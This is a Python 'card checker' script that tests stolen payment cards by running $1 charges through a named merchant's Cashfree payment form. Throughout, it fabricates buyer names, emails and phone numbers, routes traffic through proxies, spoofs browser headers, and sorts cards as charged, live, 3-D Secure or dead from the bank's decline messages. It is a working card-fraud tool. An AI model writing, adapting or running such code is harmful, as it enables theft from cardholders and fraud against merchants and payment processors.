#!/usr/bin/env python3
"""
CashFree 1$ Checker — addcmd-ready. Defines check_cf(card, proxy=None).
Format: cc|mm|yy|cvv. Returns (status, message).
"""
import ast
import base64
import html as html_lib
import json
import re
import time
import uuid

import requests
import urllib3
from faker import Faker

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

fake = Faker()
MERCHANT_NAME = "purchasealiqra"
REQ_DELAY = 0.5

# ── Parsers ────────────────────────────────────────────────────────────────


def safe_json_parse(raw):
    if not raw:
        return None
    try:
        return json.loads(raw)
    except Exception:
        pass
    try:
        return json.loads(html_lib.unescape(raw))
    except Exception:
        pass
    try:
        f = raw.strip()
        f = re.sub(r"\btrue\b", "__T__", f)
        f = re.sub(r"\bfalse\b", "__F__", f)
        f = re.sub(r"\bnull\b", "__N__", f)
        f = re.sub(r"'([^']*)'", r'"\1"', f)
        f = f.replace("__T__", "true").replace("__F__", "false").replace("__N__", "null")
        return json.loads(f)
    except Exception:
        pass
    try:
        return ast.literal_eval(raw)
    except Exception:
        pass
    return None


def get_hidden_value(html, field_id):
    eid = re.escape(field_id)
    patterns = [
        rf'id=["\']?{eid}["\']?\s+[^>]*value=["\']([^"\']*)["\']',
        rf'value=["\']([^"\']*)["\'][^>]*\sid=["\']?{eid}["\']?',
        rf'id=["\']?{eid}["\']?[^>]*value=([^\s"\'>/]+)',
    ]
    for pat in patterns:
        m = re.search(pat, html, re.S | re.I)
        if m:
            return m.group(1).strip()
    return None


def get_form_value(html, name):
    en = re.escape(name)
    patterns = [
        rf'name=["\']?{en}["\']?\s+[^>]*value=["\']([^"\']*)["\']',
        rf'value=["\']([^"\']*)["\'][^>]*\sname=["\']?{en}["\']?',
    ]
    for pat in patterns:
        m = re.search(pat, html, re.S | re.I)
        if m:
            return m.group(1).strip()
    return None


def find_between(text, start, end):
    try:
        return text.split(start)[1].split(end)[0]
    except Exception:
        return ""


def fmt_err(msg):
    if not msg:
        return ""
    return re.sub(r"<[^>]+>", "", str(msg)).strip().replace("\n", " ")


def _proxy_dict(proxy):
    """Parse any proxy format to requests dict. Handles: host:port:user:pass, user:pass@host:port, host:port."""
    if not proxy:
        return None
    if isinstance(proxy, dict):
        return proxy
    s = (proxy or "").strip()
    if not s:
        return None
    proto = "http"
    if "://" in s:
        p, s = s.split("://", 1)
        proto = p if p in ("http", "https", "socks4", "socks5") else "http"
    if "@" in s:
        u = f"{proto}://{s}"
        return {"http": u, "https": u}
    parts = s.split(":")
    if len(parts) >= 4:
        host = ":".join(parts[:-3])
        port, user, pwd = parts[-3], parts[-2], parts[-1]
        u = f"{proto}://{user}:{pwd}@{host}:{port}"
        return {"http": u, "https": u}
    if len(parts) == 2:
        u = f"{proto}://{s}"
        return {"http": u, "https": u}
    u = f"{proto}://{s}"
    return {"http": u, "https": u}


def _gen_phone():
    import random
    return (
        random.choice(["6", "7", "8", "9"])
        + "".join(str(random.randint(0, 9)) for _ in range(9))
    )


# ── Init payment (r1, r2, checkout) ─────────────────────────────────────────


def init_payment(session, card, proxy, t):
    """
    Get form, init payment, checkout. Returns (ctx, None) or (None, ("ERROR", msg)).
    ctx: {UA, px, sid, cc, name, mm, yy, cvv, t}
    """
    parts = (card or "").strip().split("|")
    if len(parts) < 4:
        return None, ("ERROR", "Invalid format cc|mm|yy|cvv")
    cc = parts[0].strip()
    mm = parts[1].strip().zfill(2)
    yy = parts[2].strip()[-2:]
    cvv = parts[3].strip()

    phone = _gen_phone()
    fmail = fake.user_name() + "@gmail.com"
    name = fake.name()
    cid = str(uuid.uuid4())
    px = _proxy_dict(proxy)

    UA = (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"
    )

    r1 = session.get(
        f"https://payments.cashfree.com/forms/{MERCHANT_NAME}",
        headers={
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "user-agent": UA,
            "upgrade-insecure-requests": "1",
        },
        allow_redirects=True,
        verify=False,
        proxies=px,
        timeout=30,
    )

    mordid = find_between(r1.text, 'merchantOrderId:"', '"')
    if not mordid:
        mordid = find_between(r1.text, "merchantOrderId:'", "'")
    if not mordid:
        m = re.search(r'merchantOrderId["\s:\']+([A-Za-z0-9_\-]+)', r1.text)
        mordid = m.group(1) if m else ""
    if not mordid:
        return None, ("ERROR", f"merchantOrderId not found")

    time.sleep(REQ_DELAY)
    r2 = session.post(
        f"https://payments.cashfree.com/plpf/forms/pggrowthsvc/v1/payment-forms/{MERCHANT_NAME}/payments",
        headers={
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "content-type": "application/json",
            "origin": "https://payments.cashfree.com",
            "referer": f"https://payments.cashfree.com/forms/{MERCHANT_NAME}",
            "user-agent": UA,
        },
        json={
            "amount": "1.00",
            "form_data": [
                {"fieldId": 14043644, "value": 1},
                {"fieldId": 14043645, "value": phone, "meta_data": {"country_code": "+91"}},
                {"fieldId": 14043646, "value": fmail},
                {"fieldId": 14043647, "value": name},
            ],
            "orderPayRequestMeta": {
                "orderId": mordid,
                "customerId": cid,
                "source": "PFormV2",
            },
        },
        allow_redirects=True,
        verify=False,
        proxies=px,
        timeout=30,
    )
    try:
        h2 = r2.json()
    except Exception:
        h2 = safe_json_parse(r2.text) or {}

    sid = h2.get("paymentSessionId", "")
    hv = h2.get("orderHash", "")
    pid = h2.get("paymentRequestId", "")
    if not sid:
        return None, ("ERROR", f"paymentSessionId not found")
    if not hv:
        return None, ("ERROR", f"orderHash not found")
    if not pid:
        return None, ("ERROR", f"paymentRequestId not found")

    time.sleep(REQ_DELAY)
    session.post(
        "https://api.cashfree.com/pg/view/sessions/checkout",
        headers={
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://payments.cashfree.com",
            "referer": "https://payments.cashfree.com/",
            "user-agent": UA,
        },
        data={
            "payment_session_id": sid,
            "platform": "jspf-c-1.0.0-x-d-c-145-w-10.0",
        },
        allow_redirects=True,
        verify=False,
        proxies=px,
        timeout=30,
    )

    ctx = {"UA": UA, "px": px, "sid": sid, "cc": cc, "name": name, "mm": mm, "yy": yy, "cvv": cvv, "t": t}
    return ctx, None


# ── Process payment (card submit → result) ──────────────────────────────────


def process_payment(session, ctx):
    """
    Submit card, 3DS, charge, thankyou. Returns (status, message).
    ctx: {UA, px, sid, cc, name, mm, yy, cvv, t}
    """
    UA = ctx["UA"]
    px = ctx["px"]
    sid = ctx["sid"]
    cc = ctx["cc"]
    name = ctx["name"]
    mm = ctx["mm"]
    yy = ctx["yy"]
    cvv = ctx["cvv"]
    t = ctx["t"]

    try:
        time.sleep(REQ_DELAY)
        r4 = session.post(
            "https://api.cashfree.com/checkout/api/checkouts/payments",
            headers={
                "accept": "*/*",
                "accept-language": "en-US,en;q=0.6",
                "content-type": "application/json",
                "origin": "https://api.cashfree.com",
                "referer": "https://api.cashfree.com/checkout/payment-method/card/",
                "sec-ch-ua": '"Not:A-Brand";v="99", "Google Chrome";v="145", "Chromium";v="145"',
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "user-agent": UA,
            },
            json={
                "payment_method": {
                    "card": {
                        "channel": "post",
                        "card_number": cc,
                        "card_holder_name": name,
                        "card_expiry_mm": mm,
                        "card_expiry_yy": yy,
                        "card_cvv": cvv,
                        "dcc": False,
                    }
                },
                "save_instrument": False,
                "risk_data": "eyJjYXJkX251bWJlcl9pbnB1dF90eXBlIjoidXNlciBwYXN0ZWQifQ==",
                "reward_ids": [],
            },
            allow_redirects=True,
            verify=False,
            proxies=px,
            timeout=30,
        )
        
        try:
            h4 = r4.json()
        except Exception:
            h4 = safe_json_parse(r4.text) or {}

        if h4.get("code") == "card_number_invalid":
            return "Invalid Card Number entered"
        if h4.get("code") == "potential_risk_found":
            return f"Potential Risk Detected"
        if "bank_processing_failure" in r4.text or h4.get("type") == "api_error":
            return f"{h4.get('code', 'api_error')}"

        cfpid = h4.get("cf_payment_id", "")
        cfptok = h4.get("cf_payment_token", "")
        cfurl = h4.get("data", {}).get("url", "")
        if not cfpid:
            return "ERROR", f"cf_payment_id not found"
        if not cfptok:
            return "ERROR", f"cf_payment_token not found"
        if not cfurl:
            return "ERROR", f"cfurl not found"

        time.sleep(REQ_DELAY)
        r5 = session.get(
            cfurl,
            headers={
                "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "user-agent": UA,
                "upgrade-insecure-requests": "1",
            },
            allow_redirects=True,
            verify=False,
            proxies=px,
            timeout=30,
        )
        html = r5.text

        if "redirectForm" in html and "creq" in html:
            return "Authentication Required"

        form_data_raw = get_hidden_value(html, "formData")
        iframe_data_raw = get_hidden_value(html, "iframeData")
        nurl = tdsid = None

        if form_data_raw and iframe_data_raw:
            fdp = safe_json_parse(form_data_raw)
            if not fdp:
                fdp = safe_json_parse(html_lib.unescape(form_data_raw)) or {}
            tds_raw = fdp.get("threeDSMethodData", "")
            if tds_raw and isinstance(tds_raw, str):
                try:
                    pad = tds_raw + "==" * (4 - len(tds_raw) % 4)
                    decoded = base64.b64decode(pad).decode("utf-8", errors="ignore")
                    tds_dec = safe_json_parse(decoded) or {}
                except Exception:
                    tds_dec = safe_json_parse(tds_raw) or {}
            elif isinstance(tds_raw, dict):
                tds_dec = tds_raw
            else:
                tds_dec = {}
            nurl = tds_dec.get("threeDSMethodNotificationURL", "")
            tdsid = tds_dec.get("threeDSServerTransID", "")
            txndata = iframe_data_raw
            txnid = get_hidden_value(html, "txnID")
            txntok = get_hidden_value(html, "txnToken")
        else:
            txndata = get_hidden_value(html, "txnData")
            txnid = get_hidden_value(html, "txnID")
            txntok = get_hidden_value(html, "txnToken")
            if not txndata:
                return "ERROR", f"txnData not found"
            if not txnid:
                return "ERROR", f"txnID not found"
            if not txntok:
                return "ERROR", f"txnToken not found"

        time.sleep(REQ_DELAY)
        r6 = session.post(
            "https://api.cashfree.com/pg/orders-card/authorization",
            headers={
                "User-Agent": UA,
                "Accept": "*/*",
                "Accept-Language": "en-US,en;q=0.9",
                "Referer": f"https://api.cashfree.com/pg/view/gateway/{txntok}",
                "Content-Type": "application/json",
                "Origin": "https://api.cashfree.com",
                "Connection": "keep-alive",
            },
            json={"transactionData": txndata, "referenceId": ""},
            allow_redirects=True,
            verify=False,
            proxies=px,
            timeout=30,
        )

        try:
            ar = r6.json()
        except Exception:
            ar = safe_json_parse(r6.text) or {}

        if ar.get("pgError") or ar.get("title"):
            pg_desc = (
                ar.get("pgError", {}).get("pgErrorDescription", ar.get("detail", "Unknown"))
            ).strip()
            if "authentication failed" in (pg_desc or "").lower():
                return f"{pg_desc}"
            return f"{pg_desc}"

        if (
            isinstance(ar.get("message"), dict)
            and ar["message"].get("responseType") == "redirect"
        ):
            return "Authentication Required"

        time.sleep(REQ_DELAY)
        r7 = session.post(
            "https://payments.cashfree.com/pgbillpayuiapi/card/direct-charge",
            headers={
                "accept": "*/*",
                "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
                "content-type": "application/json",
                "origin": "https://api.cashfree.com",
                "referer": "https://api.cashfree.com/",
                "user-agent": UA,
            },
            json={
                "transactionToken": txntok,
                "transactionId": txnid,
                "transactionData": txndata,
                "commerceIndicator": "",
            },
            allow_redirects=True,
            verify=False,
            proxies=px,
            timeout=30,
        )

        try:
            res = r7.json()
        except Exception:
            res = safe_json_parse(r7.text) or {}

        msg_o = res.get("message", {})
        clean_msg = (msg_o.get("message") or "Unknown").strip()
        if (
            res.get("status") == "SUCCESS"
            and isinstance(msg_o, dict)
            and "txnStatus" in msg_o
        ):
            st = msg_o.get("txnStatus", "")
            if st == "SUCCESS":
                return "Paid 1.0$"
            if st == "FAILED":
                ml = clean_msg.lower()
                if any(k in ml for k in ["insufficient", "over limit", "exceeds", "not sufficient", "do not honor", "restricted", "card velocity", "honor with id"]):
                    return clean_msg
                if any(k in ml for k in ["cvv", "security code", "cvv2", "invalid cvv", "invalid card", "incorrect pin", "card number"]):
                    return clean_msg
                if any(k in ml for k in ["authentication required", "3d secure", "enrolled", "strong customer"]):
                    return clean_msg
            return clean_msg

        if nurl and tdsid:
            encoded = base64.b64encode(
                json.dumps({"threeDSServerTransID": tdsid}).encode()
            ).decode()
            time.sleep(REQ_DELAY)
            try:
                session.post(
                    nurl,
                    headers={
                        "User-Agent": UA,
                        "Accept": "text/html,*/*;q=0.8",
                        "Content-Type": "application/x-www-form-urlencoded",
                        "Origin": "https://geoissuer.cardinalcommerce.com",
                        "Referer": "https://geoissuer.cardinalcommerce.com/",
                    },
                    data={"threeDSMethodData": encoded},
                    verify=False,
                    proxies=px,
                    timeout=20,
                )
            except Exception:
                pass

        time.sleep(REQ_DELAY)
        r8 = session.get(
            f"https://payments.cashfree.com/pgbillpayuiapi/gateway/thankyou/process/{txntok}",
            headers={
                "User-Agent": UA,
                "Accept": "text/html,*/*;q=0.8",
                "Referer": "https://api.cashfree.com/",
                "Upgrade-Insecure-Requests": "1",
            },
            allow_redirects=True,
            verify=False,
            proxies=px,
            timeout=30,
        )
        html2 = r8.text
        txn_st = get_form_value(html2, "txStatus")
        c_msg = get_form_value(html2, "txMsg") or "Unknown"
        txn_id = get_form_value(html2, "txnId") or ""

        if not txn_st:
            h_low = (html2 or "").lower()
            if "txnstatus=success" in h_low or '"success"' in h_low:
                return "Paid 1.0$"
            if "authentication" in h_low or "enrolled" in h_low:
                return "Authentication Required"
            return "ERROR", "Could not parse response"

        c_msg = (c_msg or "Unknown").strip()
        if str(txn_st).upper() == "SUCCESS":
            return "Paid 1.0$"
        ml = c_msg.lower()
        return c_msg

    except Exception as ex:
        return "ERROR", f"{fmt_err(str(ex))}"


# ── Main checker ────────────────────────────────────────────────────────────


def check_cf(card: str, proxy=None):
    """
    Check one card against CashFree 1$ flow.
    card: cc|mm|yy|cvv
    proxy: optional URL string or {"http": url, "https": url} dict.
    Returns: (status, message) — status in CHARGED, LIVE, VBV, CCN, DEAD, ERROR.
    """
    session = requests.Session()
    start_tm = time.time()

    def t():
        return round(time.time() - start_tm, 2)

    try:
        ctx, err = init_payment(session, card, proxy, t)
        if err:
            return err
        return process_payment(session, ctx)
    except Exception as ex:
        return "ERROR", f"{fmt_err(str(ex))}"


